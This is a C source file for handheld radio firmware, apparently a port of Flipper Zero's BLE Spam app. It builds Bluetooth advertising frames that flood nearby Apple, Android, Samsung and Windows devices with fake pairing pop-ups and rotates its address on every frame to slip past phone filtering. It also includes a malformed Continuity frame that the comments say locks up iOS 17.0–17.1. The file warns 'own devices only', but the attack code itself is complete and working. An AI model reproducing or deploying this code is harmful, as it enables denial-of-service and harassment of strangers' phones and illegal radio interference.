/* Open-UV5R-Mini: BLE SPAM (ENABLE_APP_BLESPAM): MENU -> BLUETOOTH -> BLE SPAM, after Flipper Zero's BLE Spam
 * (Willy-JL's app; the dwgx/ble-spam-esp32-boost edition adds an ESP32 that spams a second radio).
 *
 * It advertises, over and over, the frames phones react to as if a device of theirs were nearby: Apple's Continuity
 * (AirPods and Beats pairing pop-ups, the Nearby Action dialogs, and the iOS 17.0-17.1 lockup frame), Google's Fast
 * Pair ("new device" on Android), Samsung's EasySetup (Buds and Watch), Microsoft Swift Pair (the Windows "device
 * found" toast), and a name flood that fills a Bluetooth settings list. The payload bytes are the same as the
 * Flipper's: continuity.c, fastpair.c, easysetup.c, swiftpair.c and nameflood.c of that app.
 *
 * The address, which is most of why a spam works at all (a phone ignores an address it has just seen):
 *  - BT_LeAdvStop does not only stop advertising. With nothing else using Bluetooth it stops the whole stack
 *    (hci_controller_destory, interrupts 38/39 freed, the clock back, the Bluetooth heap off), and BT_LeAdvStart builds
 *    it again - clocks, PLL, the controller's calibration - and picks a new random static address for it (bt_le.c,
 *    start()). So every frame goes out from a new address, as Flipper's do.
 *  - What that costs is why the screen shows numbers: a whole Bluetooth start per frame. The app times that start and
 *    shows NEW ID and the ms. The next frame is started a few ms after the one before it was stopped, not in the same
 *    call, so that the controller has finished stopping; and each frame is left on the air for a whole advertising
 *    interval plus a margin (120 ms at least), so that a phone's scan window catches it, rather than for the start
 *    alone.
 *  - ON AIR is not the controller's word for it: BT_LeAdvStart does not look at what the controller answers to LE Set
 *    Advertising Enable. The app reads that answer out of gBtLe's log of its HCI events - only after the data that goes
 *    before it was taken too, so the disable's reply cannot pass for the enable's - and says ADV OK, ADV ... while it
 *    waits, ADV ? if no answer comes, or ADV ERR and the status byte. A refusal (0x0C, command disallowed, is what a
 *    link leaves) is then on the screen, and ON AIR is not, instead of a pop-up that never comes.
 *  - MENU start gives the radio's own Bluetooth link back (BT_Init(0)): a link holds the stack up, so there would be no
 *    new address, and a phone connected to it leaves the controller no way to advertise at all. The firmware starts
 *    the link again when the app is closed.
 *  - If something else still holds Bluetooth (another app scanning), the screen says SAME ID and BT BUSY: the frames
 *    go out, but from one address, which is much weaker - the repeats are what a phone learns to ignore.
 *  - Non-connectable. That is what a spam frame is, and BT_LeAdvStart only does non-connectable advertising anyway.
 *
 * It needs the Bluetooth backend with advertising (BT_CAP_LE_ADV); without it the app says so, like BT BEACON.
 * Leaving the app stops the advertising.
 *
 * Keys: 1-8 the kind (0 or 9: one of them at random each time), MENU start / stop, UP/DOWN the advertising interval,
 * EXIT back.
 * Its state is in .ram2 (.bss is full).
 *
 * Own devices only. Flooding other people's phones is interference with a radio service and is illegal in most
 * countries (in the US, 47 CFR 15.5 / 333; elsewhere similar), and a phone at the other end of a street is not
 * yours to test on. */
#include "app/userapp.h"
#define APP_BT 1                         /* under BLUETOOTH, the link lent to it */
#include "app/app.h"
#include "bt/bt.h"
#if BT_LE_ENABLE
#include "platform/jl_sdk/bt_le.h"       /* gBtLe: the start count (a new address?) and its HCI event log */
#endif
#include "driver/st7735s.h"
#include "ui/helper.h"
#include "ui/status.h"
#include "ui/theme.h"

#define ROW_Y(r) ((uint8_t)(15u + 10u * (r)))
#define COUNT(a) ((uint8_t)(sizeof(a) / sizeof((a)[0])))

/* the kinds, in the order of the number keys */
enum { A_PAIR, A_ACTION, A_CRASH, A_ANDROID, A_BUDS, A_WATCH, A_WINDOWS, A_NAMES, A_ALL };

/* what the controller said about advertising: unknown yet, it took it, it refused it */
enum { ADV_UNKNOWN, ADV_TAKEN, ADV_REFUSED };

static const char HEX[] = "0123456789ABCDEF";

static const char *const KINDS[A_ALL + 1] = {
	"APPLE PAIR", "APPLE POP", "APPLE CRASH", "ANDROID", "SAMSUNG BUDS", "SAMSUNG WATCH", "WINDOWS", "NAME FLOOD", "EVERYTHING",
};

/* Flipper's delays[]: the advertising interval of a frame, and at least how long it stays on the air */
static const uint16_t DELAYS[] = { 20, 50, 100, 200, 500 };

#define DWELL_MIN_MS 120u                /* a frame is left on the air at least this long */
#define SETTLE_MS     20u                /* between the stop and the next start */

/* ------------------------------------------------------------------ the frames */

/* Apple Continuity, Proximity Pair: AirPods and Beats model IDs (ECTO-1A/AppleJuice, continuity.c) */
typedef struct { uint16_t id; const char *name; } Pp_t;

static const Pp_t PP[] = {
	{ 0x0E20, "AIRPODS PRO" },      { 0x0A20, "AIRPODS MAX" },      { 0x0055, "AIRTAG" },
	{ 0x0030, "HERMES AIRTAG" },    { 0x0220, "AIRPODS" },          { 0x0F20, "AIRPODS 2" },
	{ 0x1320, "AIRPODS 3" },        { 0x1420, "AIRPODS PRO 2" },    { 0x1020, "BEATS FLEX" },
	{ 0x0620, "BEATS SOLO 3" },     { 0x0320, "POWERBEATS 3" },     { 0x0B20, "POWERBEATS PRO" },
	{ 0x0C20, "BEATS SOLO PRO" },   { 0x1120, "BEATS STUDIO BUDS" }, { 0x0520, "BEATS X" },
	{ 0x0920, "BEATS STUDIO 3" },   { 0x1720, "BEATS STUDIO PRO" }, { 0x1220, "BEATS FIT PRO" },
	{ 0x1620, "BEATS BUDS+" },
};

/* Apple Continuity, Nearby Action: the dialogs a phone offers (furiousMAC/continuity, continuity.c) */
typedef struct { uint8_t id; const char *name; } Action_t;

static const Action_t ACTIONS[] = {
	{ 0x13, "TV AUTOFILL" },     { 0x24, "VISION PRO" },     { 0x05, "APPLE WATCH" },
	{ 0x27, "TV CONNECTING" },   { 0x20, "JOIN THIS TV?" },  { 0x19, "TV AUDIO SYNC" },
	{ 0x1E, "TV COLOR BALANCE" }, { 0x09, "SETUP NEW IPHONE" }, { 0x2F, "SIGN IN" },
	{ 0x02, "TRANSFER NUMBER" }, { 0x0B, "HOMEPOD SETUP" },  { 0x01, "SETUP APPLETV" },
	{ 0x06, "PAIR APPLETV" },    { 0x0D, "HOMEKIT TV" },     { 0x2B, "APPLEID FOR TV" },
};

/* Google Fast Pair: model IDs (fastpair.c) */
typedef struct { uint32_t id; const char *name; } Fp_t;

static const Fp_t FASTPAIR[] = {
	{ 0xCD8256, "BOSE NC 700" },     { 0x821F66, "JBL FLIP 6" },      { 0x718FA4, "JBL LIVE 300" },
	{ 0x92BBBD, "PIXEL BUDS" },      { 0xD446A7, "SONY XM5" },        { 0x2D7A23, "SONY WF-1000XM4" },
	{ 0x0E30C3, "RAZER HAMMERHEAD" }, { 0x72FB00, "SOUNDCORE SPIRIT" }, { 0x00AA48, "JABRA ELITE 2" },
	{ 0x00C95C, "SONY WF-1000X" },   { 0x038CC7, "JBL TUNE760NC" },   { 0x02DD4F, "JBL TUNE770NC" },
	{ 0x05A963, "WONDERBOOM 3" },    { 0x5BACD6, "BOSE QC ULTRA" },   { 0x5BE3D4, "JBL FLIP 6" },
	{ 0x5C7CDC, "SONY XM5" },        { 0xDE215D, "SONY WF-C500" },    { 0xDEE8C0, "NOTHING EAR 2" },
	{ 0xDEEA86, "XIAOMI BUDS 4" },   { 0x567679, "PIXEL BUDS PRO" },  { 0x00000C, "GPHONES TRANSFER" },
	{ 0x0577B1, "GALAXY S23 ULTRA" }, { 0x05A9BC, "GALAXY S20+" },    { 0x000047, "ARDUINO 101" },
};

/* Samsung EasySetup: Buds model IDs, then Watch model IDs (easysetup.c) */
static const Fp_t BUDS[] = {
	{ 0xEE7A0C, "FALLBACK BUDS" }, { 0x9D1700, "FALLBACK DOTS" }, { 0x39EA48, "PURPLE BUDS2" },
	{ 0xA7C62C, "SILVER BUDS2" },  { 0x850116, "BLACK BUDS LIVE" }, { 0x3D8F41, "GRAY BUDS2" },
	{ 0x3B6D02, "CHROME BUDS2" },  { 0xAE063C, "BEIGE BUDS2" },   { 0xB8B905, "WHITE BUDS" },
	{ 0xEAAA17, "WHITE BUDS2" },   { 0xD30704, "BLACK BUDS" },    { 0x9DB006, "FRENCH BUDS" },
	{ 0x101F1A, "PURPLE LIVE" },   { 0x859608, "DARK BLUE BUDS" }, { 0x8E4503, "PINK BUDS" },
	{ 0x2C6740, "W/B BUDS2" },     { 0x3F6718, "BRONZE LIVE" },   { 0x42C519, "RED LIVE" },
	{ 0xAE073A, "B/W BUDS2" },     { 0x011716, "SLEEK BUDS2" },
};

typedef struct { uint8_t id; const char *name; } Watch_t;

static const Watch_t WATCH[] = {
	{ 0x1A, "FALLBACK WATCH" }, { 0x01, "WATCH4 44 WHT" }, { 0x02, "WATCH4 40 BLK" },
	{ 0x03, "WATCH4 40 WHT" },  { 0x04, "WATCH4 44 BLK" }, { 0x15, "WATCH5 PRO 45" },
	{ 0x16, "WATCH5 PRO GRY" }, { 0x17, "WATCH5 44 WHT" }, { 0x18, "WATCH5 W/B" },
	{ 0x1B, "WATCH6 40 BLK" },  { 0x1C, "WATCH6 40 GOLD" }, { 0x1D, "WATCH6 44 SIL" },
	{ 0x1E, "WATCH6 CL 43" },   { 0x20, "WATCH6 CL GRN" }, { 0xEC, "WATCH6 GOLF" },
	{ 0xEF, "WATCH6 TB" },
};

/* the names Windows shows in its Swift Pair toast, and the ones a name flood puts in a list */
static const char *const NAMES[] = {
	"HELLO :)", "FLOPPER :C", "AIRPODS PRO", "GALAXY BUDS2", "JBL FLIP 6", "SONY XM5",
	"XBOX CONTROLLER", "LOGITECH MOUSE", "KEYBOARD", "BOSE QC45", "PIXEL BUDS", "MARSHALL EMBERTON",
	"SAMSUNG TV", "MI BAND 8", "TILE MATE",
};

/* ------------------------------------------------------------------ the app's state */

static struct {
	uint8_t  adv[BT_ADV_MAX];
	uint8_t  len;
	uint8_t  kind;                       /* A_* */
	uint8_t  dly;                        /* into DELAYS */
	uint8_t  adv_state;                  /* ADV_*: what the controller said about the last enable */
	uint8_t  adv_seq;                    /* 0 waiting for the data, 1 for the enable, 2 done */
	uint8_t  adv_err;                    /* the status byte of a refusal */
	bool     on;
	bool     failed;
	bool     redraw, full;
	bool     wait;                       /* stopped, the next start due at .at */
	uint16_t ms;
	uint32_t next;                       /* gAppsUptimeMs of the next stop */
	uint32_t at;                         /* gAppsUptimeMs of the next start */
	uint32_t sent;
	uint32_t log_n;                      /* gBtLe.log entries already read */
	uint32_t on_ms;                      /* gAppsUptimeMs when spamming started */
	uint16_t id_ms;                      /* what the last Bluetooth start cost */
	bool     id_new;                     /* it made a new address: the stack had been stopped */
	const char *detail;                  /* the model or action of the frame shown */
} S __attribute__((section(".ram2.blespam")));

static char *put(char *o, const char *s) { while (*s) *o++ = *s++; *o = 0; return o; }
static void row(uint8_t r, const char *t, uint16_t fg) { UI_PrintPadded(t, 2, ROW_Y(r), fg, COLOR_BG, 21); }

/* ------------------------------------------------------------------ the frames, byte for byte */

/* Apple, Proximity Pair: 31 bytes, a new or "not your" pair with battery, lid and colour bytes and 16 random ones */
static uint8_t build_pair(void)
{
	const Pp_t *m = &PP[Random(COUNT(PP))];
	uint8_t *o = S.adv, n = 0;

	o[n++] = 30;                         /* AD length */
	o[n++] = 0xFF;                       /* manufacturer data */
	o[n++] = 0x4C; o[n++] = 0x00;        /* Apple */
	o[n++] = 0x07;                       /* Continuity: proximity pair */
	o[n++] = 25;                         /* its length */
	o[n++] = (m->id == 0x0055 || m->id == 0x0030) ? 0x05 : Random(2) ? 0x07 : 0x01;
	o[n++] = (uint8_t)(m->id >> 8);
	o[n++] = (uint8_t)m->id;
	o[n++] = 0x55;                       /* status */
	o[n++] = (uint8_t)((Random(10) << 4) + Random(10));
	o[n++] = (uint8_t)((Random(8) << 4) + Random(10));
	o[n++] = (uint8_t)Random(256);        /* lid counter */
	o[n++] = (uint8_t)(Random(8) + 1);    /* colour */
	o[n++] = 0x00;
	for (uint8_t k = 0; k < 16; k++)     /* the encrypted part */
		o[n++] = (uint8_t)Random(256);
	S.detail = m->name;
	return n;
}

/* Apple, Nearby Action: 11 bytes; the flags byte as Flipper sets them, more of them for the TV prompt */
static uint8_t build_action(void)
{
	const Action_t *a = &ACTIONS[Random(COUNT(ACTIONS))];
	uint8_t flags = 0xC0, n = 0;
	uint8_t *o = S.adv;

	if (a->id == 0x20 && Random(2))
		flags = 0xBF;
	if (a->id == 0x09 && Random(2))
		flags = 0x40;
	o[n++] = 10;                         /* 11 bytes with the length byte */
	o[n++] = 0xFF;
	o[n++] = 0x4C; o[n++] = 0x00;
	o[n++] = 0x0F;                       /* Continuity: nearby action */
	o[n++] = 5;
	o[n++] = flags;
	o[n++] = a->id;
	for (uint8_t k = 0; k < 3; k++)      /* authentication tag */
		o[n++] = (uint8_t)Random(256);
	S.detail = a->name;
	return n;
}

/* Apple, the iOS 17.0-17.1 lockup frame: a Nearby Action whose segment overruns into a Nearby Info one. 17 bytes, and
 * the second structure claims 16 more inside them. A phone that reads it as one locks up; fixed in iOS 17.2. */
static uint8_t build_crash(void)
{
	const Action_t *a = &ACTIONS[Random(COUNT(ACTIONS))];
	uint8_t flags = a->id == 0x20 && Random(2) ? 0xBF : a->id == 0x09 && Random(2) ? 0x40 : 0xC0;
	uint8_t n = 0;
	uint8_t *o = S.adv;

	o[n++] = 16;
	o[n++] = 0xFF;
	o[n++] = 0x4C; o[n++] = 0x00;
	o[n++] = 0x0F;                       /* Continuity: nearby action */
	o[n++] = 5;
	o[n++] = flags;
	o[n++] = a->id;
	for (uint8_t k = 0; k < 3; k++)
		o[n++] = (uint8_t)Random(256);
	o[n++] = 0x00;                       /* terminator, then a second structure inside the same AD */
	o[n++] = 0x00;
	o[n++] = 0x10;                       /* Continuity: nearby info */
	for (uint8_t k = 0; k < 3; k++)
		o[n++] = (uint8_t)Random(256);
	S.detail = "IOS 17.0-17.1";
	return n;
}

/* Google Fast Pair: 14 bytes */
static uint8_t build_android(void)
{
	const Fp_t *m = &FASTPAIR[Random(COUNT(FASTPAIR))];
	uint8_t n = 0;
	uint8_t *o = S.adv;

	o[n++] = 3;
	o[n++] = 0x03;                       /* 16-bit service list */
	o[n++] = 0x2C; o[n++] = 0xFE;        /* Fast Pair */
	o[n++] = 6;
	o[n++] = 0x16;                       /* service data */
	o[n++] = 0x2C; o[n++] = 0xFE;
	o[n++] = (uint8_t)(m->id >> 16);
	o[n++] = (uint8_t)(m->id >> 8);
	o[n++] = (uint8_t)m->id;
	o[n++] = 2;
	o[n++] = 0x0A;                       /* TX power */
	o[n++] = (uint8_t)(Random(120) - 100);
	S.detail = m->name;
	return n;
}

/* Samsung EasySetup, Buds: 31 bytes; the 27-byte segment, then a cut-off one Android pads with zeros */
static uint8_t build_buds(void)
{
	static const uint8_t MID[10] = { 0x42, 0x09, 0x81, 0x02, 0x14, 0x15, 0x03, 0x21, 0x01, 0x09 };
	static const uint8_t TAIL[10] = { 0x06, 0x3C, 0x94, 0x8E, 0x00, 0x00, 0x00, 0x00, 0xC7, 0x00 };
	const Fp_t *m = &BUDS[Random(COUNT(BUDS))];
	uint8_t n = 0, k;
	uint8_t *o = S.adv;

	o[n++] = 27;
	o[n++] = 0xFF;
	o[n++] = 0x75; o[n++] = 0x00;        /* Samsung */
	for (k = 0; k < sizeof MID; k++)
		o[n++] = MID[k];
	o[n++] = (uint8_t)(m->id >> 16);
	o[n++] = (uint8_t)(m->id >> 8);
	o[n++] = 0x01;
	o[n++] = (uint8_t)m->id;
	for (k = 0; k < sizeof TAIL; k++)
		o[n++] = TAIL[k];
	o[n++] = 16;                         /* a segment that says 16 bytes and has 2: on purpose */
	o[n++] = 0xFF;
	o[n++] = 0x75;
	S.detail = m->name;
	return n;
}

/* Samsung EasySetup, Watch: 15 bytes */
static uint8_t build_watch(void)
{
	static const uint8_t HEAD[11] = { 0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, 0x00 };
	const Watch_t *m = &WATCH[Random(COUNT(WATCH))];
	uint8_t n = 0, k;
	uint8_t *o = S.adv;

	o[n++] = 14;
	o[n++] = 0xFF;
	o[n++] = 0x75; o[n++] = 0x00;
	for (k = 0; k < sizeof HEAD; k++)
		o[n++] = HEAD[k];
	o[n - 1] = m->id;                    /* the model byte, the last of it */
	S.detail = m->name;
	return n;
}

/* Microsoft Swift Pair: the Windows "device found" toast; any name up to 24 characters fits 31 bytes */
static uint8_t build_windows(void)
{
	const char *name = NAMES[Random(COUNT(NAMES))];
	uint8_t len = 0, n = 0;
	uint8_t *o = S.adv;

	while (name[len])
		len++;
	o[n++] = (uint8_t)(6u + len);
	o[n++] = 0xFF;
	o[n++] = 0x06; o[n++] = 0x00;        /* Microsoft */
	o[n++] = 0x03;                       /* beacon ID: Swift Pair */
	o[n++] = 0x00;
	o[n++] = 0x80;                       /* reserved */
	for (uint8_t k = 0; k < len; k++)
		o[n++] = (uint8_t)name[k];
	S.detail = name;
	return n;
}

/* the name flood: flags, a complete name, the HID service, TX power */
static uint8_t build_names(void)
{
	const char *name = NAMES[Random(COUNT(NAMES))];
	uint8_t len = 0, n = 0;
	uint8_t *o = S.adv;

	while (name[len])
		len++;
	o[n++] = 2;
	o[n++] = 0x01;
	o[n++] = 0x06;
	o[n++] = (uint8_t)(len + 1u);
	o[n++] = 0x09;
	for (uint8_t k = 0; k < len; k++)
		o[n++] = (uint8_t)name[k];
	o[n++] = 3;
	o[n++] = 0x02;
	o[n++] = 0x12; o[n++] = 0x18;        /* HID */
	o[n++] = 2;
	o[n++] = 0x0A;
	o[n++] = 0x00;
	S.detail = name;
	return n;
}

static uint8_t build(void)
{
	uint8_t k = S.kind == A_ALL ? (uint8_t)Random(A_ALL) : S.kind;

	switch (k) {
	case A_PAIR:    return build_pair();
	case A_ACTION:  return build_action();
	case A_CRASH:   return build_crash();
	case A_ANDROID: return build_android();
	case A_BUDS:    return build_buds();
	case A_WATCH:   return build_watch();
	case A_WINDOWS: return build_windows();
	default:        return build_names();
	}
}

/* build the next frame and put it on the air; time what the start cost, and see whether the stack was built again
 * (a new address) or only the advertising data was swapped (the same one). The stop is the caller's and comes a few
 * ms earlier: back to back, the controller can be started again before it has finished stopping, and then it may
 * never put the frame out - which looks exactly like a phone that ignores it. */
static bool adv_start(void)
{
	bool ok;
#if BT_LE_ENABLE
	uint32_t t0 = SYSTEM_Ms(), starts = gBtLe.starts;
#endif

	S.adv_seq = 0;                       /* the enable is only known after the data before it */
	S.len = build();
	ok = (BT_Caps() & BT_CAP_LE_ADV) && BT_LeAdvStart(S.adv, S.len, DELAYS[S.dly]);
#if BT_LE_ENABLE
	{
		uint32_t dt = SYSTEM_Ms() - t0;
		S.id_ms = dt > 9999u ? 9999u : (uint16_t)dt;
		S.id_new = gBtLe.starts != starts;
	}
#endif
	if (!ok)
		return false;
	S.sent++;
	return true;
}

/* how long the frame just started stays on the air: a whole advertising interval plus a margin, so that a phone's scan
 * window catches it, and never less than the start itself took */
static uint32_t gap(void)
{
	uint32_t g = (uint32_t)DELAYS[S.dly] + 20u;

	if (g < DWELL_MIN_MS)
		g = DWELL_MIN_MS;
	if (S.id_new && (uint32_t)S.id_ms + 30u > g)
		g = (uint32_t)S.id_ms + 30u;
	return g;
}

/* stop the frame. The stop sends LE Set Advertising Enable(0) too, and its Command Complete is the same opcode
 * (0x200A) as the frame's own enable: forget the sequence, or that reply would pass for a frame the controller never
 * took and the screen would say ADV OK for it. */
static void stop_now(void)
{
	BT_LeAdvStop();
	S.adv_seq = 0;
}

/* the frame has been on the air long enough (or a key changed what it should be): stop it; due() starts the next one
 * a few ms later, when the controller has finished stopping */
static void hold(void)
{
	stop_now();
	S.wait = true;
	S.at = gAppsUptimeMs + SETTLE_MS;
}

/* what the controller answered, out of gBtLe's log of its HCI events: l[0] the size, then the event - 0x0E Command
 * Complete, the opcode's two bytes (0x2008 LE Set Advertising Data, 0x200A LE Set Advertising Enable) and the status.
 * The enable's answer is only taken after the data's, so the disable's 0x200A reply before it cannot pass for the
 * enable's. BT_LeAdvStart does not look at any of it, so without this "ON AIR" would only say that the controller
 * started, not that it took the frame. */
static void adv_events(void)
{
#if BT_LE_ENABLE
	uint32_t n = gBtLe.log_n;

	if (n - S.log_n > 8u)            /* the ring went round: what was not read is gone */
		S.log_n = n - 8u;
	while (S.log_n != n) {
		const uint8_t *l = gBtLe.log[S.log_n & 7u];
		uint8_t e[12];
		uint8_t i;

		for (i = 0; i < 12u; i++)    /* a copy: the controller may write the newest entry under us */
			e[i] = l[i];
		if (S.log_n + 1u == n) {     /* the newest: if it changed while copied, read it next tick */
			for (i = 0; i < 12u; i++)
				if (e[i] != l[i])
					return;
		}
		if (e[0] == 6 && e[1] == 0x0E) {                 /* Command Complete: number, opcode low, high, status */
			if (e[4] == 0x08 && e[5] == 0x20)            /* LE Set Advertising Data: taken */
				S.adv_seq = 1;
			else if (S.adv_seq == 1 && e[4] == 0x0A && e[5] == 0x20) {   /* then LE Set Advertising Enable */
				S.adv_err = e[6];
				S.adv_state = e[6] ? ADV_REFUSED : ADV_TAKEN;
				S.adv_seq = 2;
			}
		}
		S.log_n++;
	}
#endif
}

/* the next start due, or the frame on the air due to be changed */
static void due(void)
{
	if (!S.on)
		return;
	if (S.wait) {
		if ((int32_t)(gAppsUptimeMs - S.at) < 0)
			return;
		S.wait = false;
		if (!adv_start()) {
			S.on = false;
			S.failed = true;
			stop_now();
			S.redraw = S.full = true;
			return;
		}
		S.next = gAppsUptimeMs + gap();
		S.redraw = true;
		return;
	}
	if ((int32_t)(gAppsUptimeMs - S.next) >= 0)
		hold();
}

/* ------------------------------------------------------------------ drawing */
static void draw(bool full)
{
	char b[24], *o;
	bool ble = (BT_Caps() & BT_CAP_LE_ADV) != 0;
	const uint8_t *d = S.adv;
	uint8_t i = 0;

	if (full) {
		ST7735S_FillRect(0, 0, LCD_WIDTH, LCD_HEIGHT, COLOR_BG);
		UI_TitleBar("BLE SPAM", "");
	}
	UI_TitleRight(!ble ? "NO BLE" : !S.on ? "OFF" : S.adv_state == ADV_TAKEN ? "ON AIR" : S.adv_state == ADV_REFUSED ? "NO ADV" : "WAIT",
	              !ble || S.failed || (S.on && S.adv_state == ADV_REFUSED) ? COLOR_WARN : S.on && S.adv_state == ADV_TAKEN ? COLOR_RX : COLOR_DIM);
	row(0, KINDS[S.kind], COLOR_ACCENT);
	row(1, S.detail ? S.detail : "", COLOR_TEXT);
	o = APPS_PutInt(b, DELAYS[S.dly]);
	o = put(o, "MS  ");
	o = APPS_PutInt(o, (int)(S.sent % 100000u));
	put(o, " SENT");
	row(2, b, COLOR_TEXT);

	for (uint8_t r = 0; r < 3; r++) {    /* the frame itself, 10 bytes a row */
		o = b;
		*o = 0;
		for (uint8_t k = 0; k < 10u && i < S.len; k++, i++) {
			*o++ = HEX[d[i] >> 4];
			*o++ = HEX[d[i] & 15];
		}
		*o = 0;
		row((uint8_t)(3 + r), b, COLOR_DIM);
	}
	if (!ble || !S.sent)                 /* a whole start per frame, and whether it gave a new address */
		row(6, "", COLOR_TEXT);
	else {
		o = put(b, S.id_new ? "NEW ID " : "SAME ID ");
		o = APPS_PutInt(o, S.id_ms);
		put(o, "MS");
		row(6, b, S.id_new ? COLOR_RX : COLOR_WARN);
	}
	if (!ble)
		row(7, "NO BLE IN THIS BUILD", COLOR_WARN);
	else if (S.failed)
		row(7, "COULD NOT START", COLOR_WARN);
	else if (S.on) {                     /* did the controller take the frame, or refuse it (an HCI status byte)? */
		if (S.adv_state == ADV_TAKEN)
			row(7, "ADV OK", COLOR_RX);
		else if (S.adv_state == ADV_REFUSED) {
			o = put(b, "ADV ERR ");
			*o++ = HEX[S.adv_err >> 4];
			*o++ = HEX[S.adv_err & 15];
			*o = 0;
			row(7, b, COLOR_WARN);
		} else if ((uint32_t)(gAppsUptimeMs - S.on_ms) > 1500u)
			row(7, "ADV ?", COLOR_WARN);
		else
			row(7, "ADV ...", COLOR_DIM);
	} else
		row(7, "OWN DEVICES ONLY", COLOR_WARN);
	row(8, S.on ? "MENU STOP" : "MENU START", COLOR_DIM);
	if (ble && S.on && S.sent && !S.id_new)
		row(9, "BT BUSY: SAME ADDRESS", COLOR_WARN);
	else if (S.sent && !S.on)
		row(9, "BT LINK OFF TILL EXIT", COLOR_DIM);
	else
		row(9, "", COLOR_DIM);
	if (full)
		UI_PrintString("1-8 KIND  UP/DN IVL", 2, 118, COLOR_DIM, COLOR_BG, 1);
}

/* ------------------------------------------------------------------ the app */
static void enter(void)
{
	S.kind = A_ALL;
	S.dly = 2;
	S.on = false;
	S.failed = false;
	S.wait = false;
	S.sent = 0;
	S.ms = 0;
	S.adv_state = ADV_UNKNOWN;
	S.adv_seq = 0;
	S.adv_err = 0;
	S.id_ms = 0;
	S.id_new = false;
	S.on_ms = 0;
#if BT_LE_ENABLE
	S.log_n = gBtLe.log_n;               /* only the events from here on */
#else
	S.log_n = 0;
#endif
	S.next = gAppsUptimeMs;
	S.at = gAppsUptimeMs;
	S.len = build();                     /* one frame to show before it starts */
	S.redraw = S.full = true;
}

static void leave(void)
{
	stop_now();
	S.on = false;
	S.wait = false;
}

static AppsResult_t key(KEY_Code_t k)
{
	int d = KEY_Digit(k);               /* the digits are not next to each other in the scan codes */

	if (k == KEY_EXIT)
		return APPS_EXIT;
	if (k == KEY_MENU) {
		if (S.on) {
			S.on = false;
			S.wait = false;
			stop_now();
		} else if (!(BT_Caps() & BT_CAP_LE_ADV)) {
			S.failed = true;
		} else {
			S.failed = false;
			S.sent = 0;
			S.wait = false;
			S.adv_state = ADV_UNKNOWN;
			S.on_ms = gAppsUptimeMs;
			stop_now();
			BT_Init(0);              /* let go of the radio's own link: it holds the stack, and a link cannot advertise */
			if (adv_start()) {
				S.on = true;
				S.next = gAppsUptimeMs + gap();
			} else {
				S.failed = true;
			}
		}
		S.redraw = S.full = true;
		return APPS_STAY;
	}
	if (k == KEY_UP || k == KEY_DOWN) {
		if (k == KEY_UP && S.dly + 1u < COUNT(DELAYS))
			S.dly++;
		if (k == KEY_DOWN && S.dly)
			S.dly--;
		if (S.on)                        /* on the air now: out with the old frame, the next start uses the new setting */
			hold();
		S.redraw = true;
		return APPS_STAY;
	}
	if (d >= 0) {                        /* 1-8 the kind; 0 and 9 one of them at random */
		S.kind = d >= 1 && d <= 8 ? (uint8_t)(d - 1) : (uint8_t)A_ALL;
		if (S.on)
			hold();
		else
			S.len = build();
		S.redraw = S.full = true;
	}
	return APPS_STAY;
}

static AppsResult_t tick(bool full)
{
	due();
	adv_events();
	S.ms = (uint16_t)(S.ms + APP_TICK_MS);
	if (full || S.full) {
		draw(true);
		S.redraw = S.full = false;
		S.ms = 0;
	} else if (S.redraw && S.ms >= 200u) {   /* 20 ms frames would otherwise redraw the screen flat out */
		draw(false);
		S.redraw = false;
		S.ms = 0;
	}
	return APPS_STAY;
}

USER_APP_FULL("BLE SPAM", enter, key, tick, leave, false, false,
                              "1-8  THE KIND\n0 9  ALL AT RANDOM\nUP/DN  INTERVAL\nMENU  START/STOP\nBT OFF TILL EXIT\nEXIT  BACK", 0);
